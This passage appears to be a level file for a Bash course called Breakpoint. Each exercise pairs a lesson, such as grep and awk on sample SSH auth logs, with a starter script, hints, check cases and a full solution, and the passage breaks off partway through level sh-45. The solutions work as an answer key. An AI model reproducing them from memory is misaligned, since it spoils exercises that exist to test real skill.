# Bash track

Levels for the Bash track of Breakpoint. Each level opens with "@@@ level <id>";
scripts/lib/breakpoint-levels.mjs documents the format.

@@@ level sh-01
title: First words
act: 1
concepts: echo, variables, "$quotes"
read: start-here, bash-basics

## learn

A **script** is a list of commands. Bash runs them from top to bottom, one line at a time.

`echo` prints text. A **variable** is a name for a value: make one with `=`, and put `$` before the name to get the value back.

```bash run
NAME=Sam
DRINK="iced tea"
echo "Hello $NAME"
echo "One $DRINK, please"
```

- No spaces around the `=`. `NAME = Sam` is an error.
- A value with a space in it needs quotes, like `"iced tea"`.

A line that starts with `#` is a comment: a note for people, which Bash skips. The first line, `#!/bin/bash`, says which program should run the script.

## brief

On a Linux box, the shell is where incident response starts. Scripts store values in **variables** (`NAME=value`, no spaces around `=`) and read them back with `$NAME`.

Using the variables in the starter, print:

```text
Host: web01
Open alerts: 3
Owner: night shift
```

Put double quotes around anything with a variable in it: `echo "Owner: $OWNER"`.

## starter

```bash starter
#!/bin/bash
HOST=web01
ALERTS=3
OWNER="night shift"

echo "Host: $HOST"
```

## solution

```bash solution
#!/bin/bash
HOST=web01
ALERTS=3
OWNER="night shift"

echo "Host: $HOST"
echo "Open alerts: $ALERTS"
echo "Owner: $OWNER"
```

## hints

- One `echo` per line.
- `$ALERTS` inside double quotes is replaced by its value; inside single quotes it is printed literally.
- `OWNER` has a space in it, which is why it was assigned with quotes.

## debrief

Quoting is the single most important Bash habit. `"$VAR"` keeps a value with spaces in one piece; an unquoted `$VAR` is split into words and expanded as a wildcard, which later levels will show going wrong.

## check

- case main: Prints the status lines

@@@ level sh-46
title: Spot the mistakes
act: 1
concepts: reading errors, fixing typos
read: reading-errors, bash-basics

## learn

Every coder makes typing mistakes, every day. When Bash does not know a command, it says so:

```bash run fails
ecko "Hello"
```

The message gives the line number, the word it did not know, and the problem.

Bash does **not** warn you about a misspelt variable. It treats it as empty and carries on:

```bash run
DRINK=tea
echo "One cup of $DRNK"
```

So if part of a sentence is missing, check how you spelt the variable.

## brief

This script has **two** small typing mistakes. Fix them so that it prints:

```text
Checking web01
All done
```

Press Run first, and read the message.

## starter

```bash starter
#!/bin/bash
SERVER = web01
echo "Checking $SEVER"
echo "All done"
```

## solution

```bash solution
#!/bin/bash
SERVER=web01
echo "Checking $SERVER"
echo "All done"
```

## hints

- The message is about line 2. Bash thinks `SERVER` is a command, because of the space after it.
- There must be no spaces around the `=`.
- Then compare the name on line 3 with the name on line 2, letter by letter.

## debrief

Bash printed "All done" even though line 2 had failed. It carries on after most errors, which is why you should always read the first message and not just the last line.

## check

- case main: Prints both lines

@@@ level sh-39
title: Disk check
act: 1
concepts: $1, if, else, -ge
read: bash-if

## learn

When you run a script, you can hand it values called **arguments**. Inside the script, the first one is `$1`.

`if` runs some lines only when a test is true. `else` runs other lines when it is not. `fi` ("if" backwards) marks the end.

```bash run args="31"
TEMP=$1

if [ "$TEMP" -ge 30 ]; then
  echo "Too hot: $TEMP degrees"
else
  echo "Fine: $TEMP degrees"
fi
```

Numbers are compared with short words, not signs:

| Write | Means |
| --- | --- |
| `-eq` and `-ne` | equal, not equal |
| `-gt` and `-lt` | more than, less than |
| `-ge` and `-le` | at least, at most |

The spaces just inside `[ ` and ` ]` must be there.

## brief

The script is given how full a disk is, as a percentage. If it is **90 or more**, print:

```text
ALERT: disk is 93% full
```

If it is lower, print:

```text
OK: disk is 40% full
```

## files

```args case=main
93
```

```args case=low
40
```

```args case=edge
90
```

## starter

```bash starter
#!/bin/bash
DISK=$1

# If DISK is 90 or more, print the ALERT line.
# Otherwise, print the OK line.
echo "ALERT: disk is $DISK% full"
```

## solution

```bash solution
#!/bin/bash
DISK=$1

if [ "$DISK" -ge 90 ]; then
  echo "ALERT: disk is $DISK% full"
else
  echo "OK: disk is $DISK% full"
fi
```

## hints

- The test is `[ "$DISK" -ge 90 ]`. `-ge` means "greater than or equal to".
- Put `if` before the test and `; then` after it. The `echo` you already have goes on the next line.
- Add `else`, the OK line, and `fi` at the end.

## debrief

A full disk stops logs from being written, so it can hide an attack as well as break a server. A check like this usually runs every few minutes.

## check

- case main: 93% full
- case low: 40% full
- case edge: Exactly 90%

@@@ level sh-47
title: Is it the admin?
act: 1
concepts: comparing text, if, else
read: bash-if, bash-tests

## learn

Numbers are compared with words like `-ge`. **Text** is compared with `=`, which asks "are these the same?", or `!=`, which asks "are these different?"

```bash run args="cat"
PET=$1

if [ "$PET" = "dog" ]; then
  echo "$PET goes for walks"
else
  echo "$PET stays at home"
fi
```

This `=` has a space on each side. The one that makes a variable has none.

## brief

The script is given a user name. If it is `root`, the most powerful account on a Linux machine, print:

```text
root: take care
```

For anyone else, such as `ana`:

```text
ana: normal user
```

## files

```args case=main
root
```

```args case=other
ana
```

## starter

```bash starter
#!/bin/bash
NAME=$1

# Compare NAME with root.
echo "$NAME: take care"
```

## solution

```bash solution
#!/bin/bash
NAME=$1

if [ "$NAME" = "root" ]; then
  echo "$NAME: take care"
else
  echo "$NAME: normal user"
fi
```

## hints

- The test is `[ "$NAME" = "root" ]`.
- Put `if` before it and `; then` after it.
- Add `else`, the other line, and `fi` at the end.

## debrief

The quotes round `"$NAME"` matter. If somebody runs the script with no name at all, the test still works, because Bash sees an empty piece of text and not a gap.

## check

- case main: root
- case other: Another user

@@@ level sh-48
title: How bad is it?
act: 1
concepts: if, elif, else
read: bash-if

## learn

`if` and `else` give you two choices. For more, add `elif`, which is short for "else if". It needs its own `; then`.

```bash run args="14"
AGE=$1

if [ "$AGE" -ge 18 ]; then
  echo "adult ticket"
elif [ "$AGE" -ge 5 ]; then
  echo "child ticket"
else
  echo "free"
fi
```

Bash tries the tests from top to bottom, and stops at the **first** one that is true. 14 is not 18 or more, so it moves on. It is 5 or more, so it prints "child ticket" and skips the rest.

## brief

Security tools often give a problem a score from 0 to 10. The script is given a score. Print how serious it is:

- 7 or more: `high`
- 4 or more: `medium`
- anything lower: `low`

For a score of `5`:

```text
medium
```

## files

```args case=main
5
```

```args case=high
9
```

```args case=low
1
```

```args case=edge
7
```

## starter

```bash starter
#!/bin/bash
SCORE=$1

if [ "$SCORE" -ge 7 ]; then
  echo "high"
# Add an elif for medium here.
else
  echo "low"
fi
```

## solution

```bash solution
#!/bin/bash
SCORE=$1

if [ "$SCORE" -ge 7 ]; then
  echo "high"
elif [ "$SCORE" -ge 4 ]; then
  echo "medium"
else
  echo "low"
fi
```

## hints

- The new part goes between the first `echo` and the `else`.
- The line is `elif [ "$SCORE" -ge 4 ]; then`.
- Under it: `echo "medium"`. There is still only one `fi`, at the end.

## debrief

The order matters. If the test for 4 came first, a score of 9 would pass it and be called medium. Start with the strictest test.

## check

- case main: A score of 5
- case high: A score of 9
- case low: A score of 1
- case edge: Exactly 7

@@@ level sh-49
title: Space left
act: 1
concepts: $1 and $2, arithmetic $(( ))
read: bash-basics, bash-loops

## learn

A script can take more than one argument. The first is `$1` and the second is `$2`.

Sums go inside `$(( ))`. Bash works out the answer and puts it in their place.

```bash run args="20,6"
SEATS=$1
TAKEN=$2

FREE=$((SEATS - TAKEN))
echo "$FREE seats free"
```

You can use `+`, `-`, `*` and `/`. Bash only knows whole numbers, so `7 / 2` gives 3.

## brief

The script is given two numbers: the size of a disk in GB, then how much of it is used. Print how much is **left**. For `500` and `380`:

```text
120 GB free
```

## files

```args case=main
500
380
```

```args case=full
250
250
```

## starter

```bash starter
#!/bin/bash
SIZE=$1
USED=$2

# Work out how much is left, then print it.
echo "$SIZE GB free"
```

## solution

```bash solution
#!/bin/bash
SIZE=$1
USED=$2

FREE=$((SIZE - USED))
echo "$FREE GB free"
```

## hints

- Take the used space away from the size: `$((SIZE - USED))`.
- Store it: `FREE=$((SIZE - USED))`, with no spaces around the `=`.
- Then print `$FREE` instead of `$SIZE`.

## debrief

Without the `$(( ))`, Bash treats a sum as plain text. `FREE=$SIZE-$USED` would store `500-380`, minus sign and all.

## check

- case main: 500 GB, 380 used
- case full: A full disk

@@@ level sh-02
title: Arguments
act: 1
concepts: $1 $2, $#, if [ ], exit codes
read: bash-if, bash-basics

## learn

Every script knows how many arguments it was given: the number is in `$#`. The arguments themselves are `$1`, `$2` and so on.

A script can also stop early with `exit` and a number. **0 means it worked. Any other number means it failed.** Other programs read that number to see how it went.

```bash run args="Sam"
if [ "$#" -eq 0 ]; then
  echo "Please give me a name"
  exit 1
fi

echo "Hello $1"
```

There is one argument here, so the test is not true and the script carries on. With none, it would print the message and stop at `exit 1`.

## brief

Scripts take **arguments**: the first is `$1`, the second `$2`, and `$#` is how many there are. This script is run as `lock-check USER DAYS`.

- With two arguments, print `Checking USER for logins in the last DAYS days`
- With any other number, print `usage: lock-check USER DAYS` and **exit with status 1**, so other tools can tell it failed

The checker runs your script with different arguments, and checks the exit status as well as the output.

## files

```args case=main
alice
30
```

```args case=none
```

```args case=one
bob
```

## starter

```bash starter
#!/bin/bash
# $# is the number of arguments; $1 and $2 are the first two.
echo "Checking $1 for logins in the last $2 days"
```

## solution

```bash solution
#!/bin/bash
if [ "$#" -ne 2 ]; then
  echo "usage: lock-check USER DAYS"
  exit 1
fi
echo "Checking $1 for logins in the last $2 days"
```

## hints

- `if [ "$#" -ne 2 ]; then ... fi` runs its body when there are not exactly two arguments. `-ne` means "not equal" for numbers.
- `exit 1` stops the script with status 1. Status 0 means success; anything else means failure.
- Spaces matter inside `[ ]`: `[ "$#" -ne 2 ]`, not `["$#" -ne 2]`.

## debrief

Exit codes are how shell tools talk to each other: `if grep -q ...`, `cmd1 && cmd2` and cron alerting all depend on them. A script that prints an error but exits 0 looks like a success to everything that calls it.

## check

- case main: Two arguments
- case none: No arguments
- case one: Only one argument

@@@ level sh-50
title: First and last
act: 1
concepts: head, tail, reading files
read: bash-pipes

## learn

Logs can be thousands of lines long. `head` prints the start of a file, and `tail` prints the end. `-n` says how many lines.

```file queue.txt
Ann
Bob
Cy
Dee
```

```bash run
echo "Next:"
head -n 2 queue.txt
echo "Last in line:"
tail -n 1 queue.txt
```

## brief

`door.log` records who used a door. New lines are added at the end. Print the **first** line, then the **last two**:

```text
First:
08:01 ana in
Latest:
08:15 dan in
08:20 ana out
```

## files

```file door.log
08:01 ana in
08:02 ben in
08:09 cat in
08:15 dan in
08:20 ana out
```

```file door.log case=evening
18:00 eve in
18:05 fay in
18:30 eve out
18:31 fay out
```

## starter

```bash starter
#!/bin/bash
echo "First:"
# Print the first line of door.log.
echo "Latest:"
# Print the last two lines.
```

## solution

```bash solution
#!/bin/bash
echo "First:"
head -n 1 door.log
echo "Latest:"
tail -n 2 door.log
```

## hints

- For the first line: `head -n 1 door.log`.
- For the last two, use `tail`, with a different number.

## debrief

`tail` is often the first command people type when something breaks, because the newest lines are at the bottom. On a real machine, `tail -f` keeps watching and prints new lines as they arrive.

## check

- case main: The morning's log
- case evening: The evening's log

@@@ level sh-40
title: Find the lines
act: 1
concepts: grep, reading files
read: bash-grep

## learn

`grep` searches a file and prints every line that contains some text. Give it the text first, then the name of the file.

```file shopping.txt
milk 2
bread 1
oat milk 1
```

```bash run
grep "milk" shopping.txt
```

It prints the whole line, not just the word that matched. Capital letters matter: `grep "Milk"` would find nothing here.

## brief

`door.log` records who used a door, and whether they were let in. Open its tab to read it.

Print every line where somebody was **denied**:

```text
08:02 ben denied
08:09 cat denied
```

## files

```file door.log
08:01 ana allowed
08:02 ben denied
08:04 ana allowed
08:09 cat denied
08:15 dan allowed
```

```file door.log case=evening
18:30 dan denied
18:31 dan denied
18:32 dan allowed
```

## starter

```bash starter
#!/bin/bash
# cat prints a whole file. Use grep to print only the denied lines.
cat door.log
```

## solution

```bash solution
#!/bin/bash
grep "denied" door.log
```

## hints

- Press Run to see the whole file first.
- Replace the `cat` line with `grep`.
- The text comes first and the file second: `grep "denied" door.log`.

## debrief

`grep` is the tool you will use most. Logs are long, and nearly all of them are boring: the skill is in choosing text that finds the few lines that matter.

## check

- case main: The morning's log
- case evening: The evening's log

@@@ level sh-51
title: Everything but
act: 1
concepts: grep -v
read: bash-grep

## learn

`grep` prints the lines that match. With `-v` it does the opposite: it prints the lines that do **not**.

```file shopping.txt
milk 2
bread 1
oat milk 1
eggs 6
```

```bash run
grep -v "milk" shopping.txt
```

Letters like `-v` are called **options**. They go after the command's name, and change what it does.

## brief

`checks.log` lists the health checks on some servers. Most are `ok`, and nobody needs to read those. Print every line that is **not** `ok`:

```text
db02 slow
mail01 down
```

## files

```file checks.log
web01 ok
db02 slow
web02 ok
mail01 down
```

```file checks.log case=later
web01 down
db02 ok
web02 full
```

## starter

```bash starter
#!/bin/bash
# This prints the ok lines. Print all the others instead.
grep "ok" checks.log
```

## solution

```bash solution
#!/bin/bash
grep -v "ok" checks.log
```

## hints

- You only need to add one option.
- It goes between `grep` and the text: `grep -v "ok" checks.log`.

## debrief

You could search for `slow` and `down`, but then you would miss `full`. Hiding the lines you know are fine, then reading the rest, is a good way to find problems you did not expect.

## check

- case main: The first round of checks
- case later: A later round

@@@ level sh-03
title: Count with grep
act: 1
concepts: grep -c, command substitution $( )
read: bash-grep

## learn

`grep -c` prints **how many** lines matched, instead of the lines.

To keep what a command prints, wrap it in `$( )`. Then it can go into a variable.

```file shopping.txt
milk 2
bread 1
oat milk 1
```

```bash run
found=$(grep -c "milk" shopping.txt)
echo "Milk is on $found lines"
```

Bash runs the command inside the brackets first, then puts what it printed in their place.

## brief

`grep` prints the lines of a file that match a pattern; `grep -c` prints how many lines matched instead. `$(command)` captures a command's output so you can use it inside another line.

Count the failed password attempts in `auth.log` and print:

```text
7 failed logins
```

## files

```file auth.log
Mar 14 02:10:41 web01 sshd[2190]: Accepted publickey for deploy from 10.0.4.12 port 50110 ssh2
Mar 14 02:13:05 web01 sshd[2201]: Failed password for root from 203.0.113.9 port 52144 ssh2
Mar 14 02:13:09 web01 sshd[2203]: Failed password for invalid user oracle from 203.0.113.9 port 52150 ssh2
Mar 14 02:13:12 web01 sshd[2205]: Failed password for root from 203.0.113.9 port 52162 ssh2
Mar 14 02:13:20 web01 sshd[2207]: Connection closed by 203.0.113.9 port 52170 [preauth]
Mar 14 02:14:02 web01 sshd[2210]: Failed password for invalid user admin from 198.51.100.23 port 40022 ssh2
Mar 14 02:14:05 web01 sshd[2212]: Failed password for invalid user admin from 198.51.100.23 port 40031 ssh2
Mar 14 02:15:00 web01 CRON[2230]: pam_unix(cron:session): session opened for user root
Mar 14 02:16:44 web01 sshd[2240]: Failed password for deploy from 192.0.2.44 port 1022 ssh2
Mar 14 02:16:51 web01 sshd[2242]: Failed password for deploy from 192.0.2.44 port 1023 ssh2
Mar 14 02:17:30 web01 sshd[2250]: Accepted password for deploy from 192.0.2.44 port 1030 ssh2
```

```file auth.log case=quiet
Mar 15 08:00:01 web01 sshd[3001]: Accepted publickey for deploy from 10.0.4.12 port 51000 ssh2
```

## starter

```bash starter
#!/bin/bash
count=0
# Set count from grep -c, then print the message.
echo "$count failed logins"
```

## solution

```bash solution
#!/bin/bash
count=$(grep -c "Failed password" auth.log)
echo "$count failed logins"
```

## hints

- `grep -c "Failed password" auth.log` prints just a number.
- `count=$(...)` stores a command's output in a variable.
- When nothing matches, `grep -c` prints `0` (and exits with status 1, which is fine here).

## debrief

`grep -c` counts matching **lines**, not matches: a line with the phrase twice still counts once. For counting every occurrence, combine `grep -o` (one match per line) with `wc -l`.

## check

- case main: The sample log
- case quiet: Nothing failed

@@@ level sh-41
title: Pick the columns
act: 1
concepts: awk, fields
read: bash-awk

## learn

`awk` cuts each line into **fields** at the spaces. `$1` is the first field, `$2` is the second, and so on.

```file shopping.txt
milk 2 dairy
bread 1 bakery
```

```bash run
awk '{print $3, $1}' shopping.txt
```

The instruction goes in **single quotes**, because in double quotes Bash would try to use `$1` itself. The comma puts a space between the two fields.

## brief

Each line of `door.log` has a time, a name and a result. Print just the **name**, then the **time**, for every line:

```text
ana 08:01
ben 08:02
ana 08:04
```

## files

```file door.log
08:01 ana allowed
08:02 ben denied
08:04 ana allowed
```

```file door.log case=evening
18:30 dan denied
18:32 eve allowed
```

## starter

```bash starter
#!/bin/bash
# This prints the first field. Print the name, then the time.
awk '{print $1}' door.log
```

## solution

```bash solution
#!/bin/bash
awk '{print $2, $1}' door.log
```

## hints

- Count along the line: the time is field 1 and the name is field 2.
- To print two fields, put a comma between them.
- The name comes first: `print $2, $1`.

## debrief

`awk` is a whole programming language, but most people only ever use `{print $2}`. That alone turns a messy log into a clean list.

## check

- case main: The morning's log
- case evening: The evening's log

@@@ level sh-42
title: Join them up
act: 1
concepts: pipes, grep, awk
read: bash-pipes

## learn

The `|` sign is called a **pipe**. It takes what one command prints and hands it to the next one, instead of showing it on the screen.

```file shopping.txt
milk 2 dairy
bread 1 bakery
cheese 1 dairy
```

```bash run
grep "dairy" shopping.txt | awk '{print $1}'
```

`grep` keeps the two dairy lines. `awk` gets only those, and prints the first field of each. Notice that `awk` has no file name now: its lines come through the pipe.

Build a pipe one piece at a time. Run the first command alone, look at the output, then add the next.

## brief

Print the **names** of the people who were denied, one per line:

```text
ben
cat
```

You have used both halves of this in the last two levels. Join them with a pipe.

## files

```file door.log
08:01 ana allowed
08:02 ben denied
08:04 ana allowed
08:09 cat denied
08:15 dan allowed
```

```file door.log case=evening
18:30 dan denied
18:31 eve denied
18:32 dan allowed
```

## starter

```bash starter
#!/bin/bash
# Send these lines through a pipe to awk, and print only the name.
grep "denied" door.log
```

## solution

```bash solution
#!/bin/bash
grep "denied" door.log | awk '{print $2}'
```

## hints

- Keep the `grep` line, and add ` | awk '...'` to the end of it.
- The name is the second field: `{print $2}`.
- Do not give `awk` the file name, or it will read the whole file and ignore the pipe.

## debrief

Small tools joined with pipes is the big idea behind the command line. Each one does a single job, and you decide how to connect them.

## check

- case main: The morning's log
- case evening: The evening's log

@@@ level sh-04
title: Root attempts
act: 1
concepts: grep, awk fields, pipes
read: bash-grep, bash-awk

## learn

The more words you give `grep`, the fewer wrong lines it finds. Here, `"to Ann"` would match both of these lines. Adding the word that comes next fixes it.

```file post.txt
09:10 van2 Parcel for shop to Ann at desk 4
09:15 van2 Parcel for shop to Annabel at desk 9
```

```bash run
grep "to Ann at" post.txt | awk '{print $1, $9}'
```

To find a field's number, count the words along the line: `09:10` is 1, `van2` is 2, `Parcel` is 3, and so on until `4`, which is 9.

## brief

Show every failed password attempt **for root**, as the time and the source IP:

```text
02:13:05 203.0.113.9
02:13:12 203.0.113.9
```

`awk '{print $3}'` prints the third whitespace-separated field of each line. Count the fields in a failed-root line to find the IP. Lines for `invalid user root` should not appear: `root` must be the account name.

## files

```file auth.log
Mar 14 02:13:05 web01 sshd[2201]: Failed password for root from 203.0.113.9 port 52144 ssh2
Mar 14 02:13:09 web01 sshd[2203]: Failed password for invalid user oracle from 203.0.113.9 port 52150 ssh2
Mar 14 02:13:12 web01 sshd[2205]: Failed password for root from 203.0.113.9 port 52162 ssh2
Mar 14 02:14:02 web01 sshd[2210]: Failed password for invalid user admin from 198.51.100.23 port 40022 ssh2
Mar 14 02:15:00 web01 CRON[2230]: pam_unix(cron:session): session opened for user root
Mar 14 02:16:44 web01 sshd[2240]: Failed password for deploy from 192.0.2.44 port 1022 ssh2
```

```file auth.log case=more
Mar 15 01:00:00 db02 sshd[1]: Failed password for root from 10.0.0.9 port 5000 ssh2
Mar 15 01:00:01 db02 sshd[2]: Failed password for invalid user root2 from 10.0.0.9 port 5001 ssh2
Mar 15 01:00:02 db02 sshd[3]: Failed password for rootkit from 10.0.0.9 port 5002 ssh2
Mar 15 01:00:03 db02 sshd[4]: Accepted password for root from 10.0.0.9 port 5003 ssh2
Mar 15 01:00:09 db02 sshd[5]: Failed password for root from 198.51.100.7 port 5004 ssh2
```

## starter

```bash starter
#!/bin/bash
# Find the failed-root lines, then print the time and IP fields.
grep "Failed password" auth.log
```

## solution

```bash solution
#!/bin/bash
grep "Failed password for root from" auth.log | awk '{print $3, $11}'
```

## hints

- Match the account exactly with the words around it: `"Failed password for root from"`. That skips `rootkit` and `invalid user root2`.
- Count the fields: `Mar`=1, `14`=2, the time=3, ... the IP is field 11.
- `awk '{print $3, $11}'` prints two fields separated by a space.

## debrief

Matching `root` on its own would also catch `rootkit`, `root2` and every cron line that mentions root. Anchoring a pattern with the text around it is the cheapest way to cut false positives.

## check

- case main: The sample log
- case more: Look-alike account names

@@@ level sh-52
title: Write it down
act: 1
concepts: saving output with > and >>
read: bash-basics

## learn

`>` sends what a command prints into a file, instead of showing it. `>>` adds to the end of a file that is already there.

```bash run
echo "milk" > list.txt
echo "bread" >> list.txt
cat list.txt
```

`cat` prints the file, so we can see what went in.

Take care: `>` **replaces** the whole file. If the second line had used `>`, the milk would be gone.

## brief

Make a small report in a file called `report.txt`. It should hold a title, then every `denied` line from `door.log`. The last line of the script prints it:

```text
Denied today
08:02 ben denied
08:09 cat denied
```

## files

```file door.log
08:01 ana allowed
08:02 ben denied
08:09 cat denied
```

```file door.log case=evening
18:30 dan denied
18:32 dan allowed
```

## starter

```bash starter
#!/bin/bash
echo "Denied today" > report.txt

# Find the denied lines, and add them to report.txt.
grep "denied" door.log > /dev/null

cat report.txt
```

## solution

```bash solution
#!/bin/bash
echo "Denied today" > report.txt

grep "denied" door.log >> report.txt

cat report.txt
```

## hints

- `/dev/null` is a place where output is thrown away. Send it to `report.txt` instead.
- Use `>>`, so that the title stays.
- The line is `grep "denied" door.log >> report.txt`.

## debrief

Saving what you found, as you find it, is a good habit. Screens scroll and windows get closed, but a file is still there tomorrow.

## check

- case main: The morning's log
- case evening: The evening's log
- require />>/: Add the lines to report.txt with >>.

@@@ level sh-43
title: Count the repeats
act: 1
concepts: sort, uniq -c, pipes
read: bash-pipes

## learn

`uniq -c` joins lines that are the same, and counts them. It only looks at lines **next to each other**, so `sort` them first.

```file votes.txt
tea
coffee
tea
tea
```

```bash run
sort votes.txt | uniq -c
```

`uniq -c` puts spaces before each number to line them up. If you do not want them, send the result through `awk '{print $1, $2}'`:

```bash run
sort votes.txt | uniq -c | awk '{print $1, $2}'
```

## brief

`names.txt` lists who tried to log in, one name per line. Count how many times each name appears, in alphabetical order:

```text
3 ana
1 ben
2 root
```

There should be no spaces before the numbers.

## files

```file names.txt
root
ana
ben
ana
root
ana
```

```file names.txt case=other
guest
admin
guest
```

## starter

```bash starter
#!/bin/bash
# Count the repeated names, then tidy the spaces.
sort names.txt
```

## solution

```bash solution
#!/bin/bash
sort names.txt | uniq -c | awk '{print $1, $2}'
```

## hints

- Press Run. The same names are now next to each other, ready to be counted.
- Add ` | uniq -c` to the end of the line, and run it again.
- Then add ` | awk '{print $1, $2}'` to remove the spaces.

## debrief

If you leave out `sort`, `ana` would be counted three separate times, as 1 each. When a count looks too low, check the sorting first.

## check

- case main: Six logins
- case other: Different names

@@@ level sh-05
title: Top talkers
act: 1
concepts: grep -o, sort, uniq -c, head
read: bash-pipes

## learn

You can count repeats already. To rank them, sort again, this time by the number.

```file votes.txt
tea
coffee
tea
water
coffee
tea
juice
```

```bash run
sort votes.txt | uniq -c | sort -k1,1nr -k2,2 | head -2
```

The second `sort` looks harder than it is. `-k1,1nr` means "by field 1, as a number (`n`), biggest first (`r`)". `-k2,2` means "and if those are equal, by field 2".

`head -2` keeps the first two lines and drops the rest.

## brief

The classic Unix pipeline: count which IPs failed most often and show the **top three**, busiest first:

```text
6 203.0.113.9
5 198.51.100.23
2 192.0.2.44
```

The starter code already pulls out the IPs, one per line. Add the rest to the end of the pipe, one piece at a time:

1. count the repeats
2. sort by the count, biggest first. If two counts are equal, sort those by the IP
3. keep the top three
4. tidy the spaces with `awk '{print $1, $2}'`

Press Run after each piece to see what it does.

## files

```file auth.log
Mar 14 02:13:05 web01 sshd[2201]: Failed password for root from 203.0.113.9 port 52144 ssh2
Mar 14 02:13:07 web01 sshd[2202]: Failed password for root from 203.0.113.9 port 52146 ssh2
Mar 14 02:13:09 web01 sshd[2203]: Failed password for invalid user oracle from 203.0.113.9 port 52150 ssh2
Mar 14 02:13:12 web01 sshd[2205]: Failed password for root from 203.0.113.9 port 52162 ssh2
Mar 14 02:13:15 web01 sshd[2206]: Failed password for root from 203.0.113.9 port 52164 ssh2
Mar 14 02:13:19 web01 sshd[2207]: Failed password for root from 203.0.113.9 port 52168 ssh2
Mar 14 02:14:02 web01 sshd[2210]: Failed password for invalid user admin from 198.51.100.23 port 40022 ssh2
Mar 14 02:14:05 web01 sshd[2212]: Failed password for invalid user admin from 198.51.100.23 port 40031 ssh2
Mar 14 02:14:09 web01 sshd[2213]: Failed password for invalid user guest from 198.51.100.23 port 40035 ssh2
Mar 14 02:14:11 web01 sshd[2214]: Failed password for invalid user test from 198.51.100.23 port 40039 ssh2
Mar 14 02:14:15 web01 sshd[2215]: Failed password for invalid user user from 198.51.100.23 port 40042 ssh2
Mar 14 02:16:44 web01 sshd[2240]: Failed password for deploy from 192.0.2.44 port 1022 ssh2
Mar 14 02:16:51 web01 sshd[2242]: Failed password for deploy from 192.0.2.44 port 1023 ssh2
Mar 14 02:17:00 web01 sshd[2243]: Failed password for ana from 10.0.4.20 port 6000 ssh2
Mar 14 02:17:30 web01 sshd[2250]: Accepted password for deploy from 192.0.2.44 port 1030 ssh2
Mar 14 02:18:00 web01 sshd[2251]: Accepted password for ana from 10.0.4.20 port 6001 ssh2
```

```file auth.log case=ties
Mar 16 03:00:01 web01 sshd[1]: Failed password for root from 203.0.113.80 port 1 ssh2
Mar 16 03:00:02 web01 sshd[2]: Failed password for root from 198.51.100.7 port 2 ssh2
Mar 16 03:00:03 web01 sshd[3]: Failed password for root from 203.0.113.80 port 3 ssh2
Mar 16 03:00:04 web01 sshd[4]: Failed password for root from 198.51.100.7 port 4 ssh2
Mar 16 03:00:05 web01 sshd[5]: Failed password for root from 10.9.9.9 port 5 ssh2
Mar 16 03:00:06 web01 sshd[6]: Failed password for root from 192.0.2.1 port 6 ssh2
Mar 16 03:00:07 web01 sshd[7]: Failed password for root from 10.9.9.9 port 7 ssh2
Mar 16 03:00:08 web01 sshd[8]: Failed password for root from 10.9.9.9 port 8 ssh2
```

## starter

```bash starter
#!/bin/bash
grep "Failed password" auth.log | grep -oE "from [0-9.]+" | awk '{print $2}'
# ...count, sort and keep the top three
```

## solution

```bash solution
#!/bin/bash
grep "Failed password" auth.log \
  | grep -oE "from [0-9.]+" \
  | awk '{print $2}' \
  | sort | uniq -c \
  | sort -k1,1nr -k2,2 \
  | head -3 \
  | awk '{print $1, $2}'
```

## hints

- To count, add ` | sort | uniq -c`. The `sort` has to come first.
- To rank them, add ` | sort -k1,1nr -k2,2`, just like the example.
- `head -3` keeps the first three lines.
- The pipe can stay on one long line. To split it, end each line with a backslash.

## debrief

`sort | uniq -c | sort -rn | head` is one of the most useful lines in security work: it turns any column of any log into a ranked list. It works on web logs, DNS logs, process names and user agents alike.

## check

- case main: The sample log
- case ties: Equal counts

@@@ level sh-53
title: Roll call
act: 1
concepts: for loops
read: bash-loops

## learn

A **for loop** runs the same lines once for each thing in a list. The list is just words with spaces between them.

```bash run
for FRUIT in apple pear plum; do
  echo "I like $FRUIT"
done
echo "That is all"
```

The first time round, `FRUIT` is `apple`. The next time it is `pear`, and so on. You choose the name.

The lines between `do` and `done` are repeated. The last `echo` comes after `done`, so it runs once.

Press **Step** to watch a loop go round, one line at a time.

## brief

Print one line for each of the three servers, `web01`, `db02` and `mail01`, then a last line:

```text
Checking web01
Checking db02
Checking mail01
All checked
```

## starter

```bash starter
#!/bin/bash
# Add the other two servers, and change the line inside the loop.
for SERVER in web01; do
  echo "$SERVER"
done
echo "All checked"
```

## solution

```bash solution
#!/bin/bash
for SERVER in web01 db02 mail01; do
  echo "Checking $SERVER"
done
echo "All checked"
```

## hints

- The names go one after another, with spaces and no commas: `web01 db02 mail01`.
- Inside the loop, print `"Checking $SERVER"`.

## debrief

Swap `echo` for a real command and this becomes useful straight away: one loop can check, copy to or restart every server you look after.

## check

- case main: Three servers
- require /\bfor\b/: Use a for loop, so it would work for a longer list too.

@@@ level sh-44
title: Every file
act: 1
concepts: for loops, *, counting
read: bash-loops

## learn

A **for loop** runs the same lines once for each thing in a list. `*` stands for "every file here", so `letters/*` is every file in the `letters` folder.

```bash run
mkdir letters
touch letters/ann.txt letters/bob.txt

count=0
for file in letters/*; do
  echo "Found $file"
  count=$((count + 1))
done
echo "$count letters"
```

The lines between `do` and `done` are repeated. Each time round, `file` is the next name.

Sums go inside `$(( ))`. So `count=$((count + 1))` means "make count one bigger". `count` starts at 0, before the loop.

## brief

Print a line for every file in the `reports` folder, then the total:

```text
Checking reports/april.txt
Checking reports/march.txt
2 files checked
```

Put double quotes round anything with a variable in it. Some file names have spaces.

## files

```file reports/march.txt
all quiet
```

```file reports/april.txt
one alert
```

```file "reports/may draft.txt" case=more
not finished
```

## starter

```bash starter
#!/bin/bash
count=0
for file in reports/*; do
  # Print the "Checking" line, then add one to count.
  echo "$file"
done
echo "$count files checked"
```

## solution

```bash solution
#!/bin/bash
count=0
for file in reports/*; do
  echo "Checking $file"
  count=$((count + 1))
done
echo "$count files checked"
```

## hints

- Change the `echo` inside the loop to `echo "Checking $file"`.
- To add one: `count=$((count + 1))`. There are no spaces around the `=`.
- The adding goes inside the loop, between `do` and `done`.

## debrief

Quotes matter here because of names like `may draft.txt`. Without them, many commands would see two files, `may` and `draft.txt`, and find neither.

## check

- case main: Two reports
- case more: A name with a space

@@@ level sh-45
title: What kind of file?
act: 1
concepts: case, patterns
read: bash-case

## learn

`case` compares a value with several patterns, and runs the lines for the first one that fits. In a pattern, `*` means "anything", and `|` means "or".

```bash run args="holiday.jpg"
case "$1" in
  *.jpg|*.png)
    echo "$1 is a picture"
    ;;
  *.mp3)
    echo "$1 is music"
    ;;
  *)
    echo "$1 is something else"
    ;;
esac
```

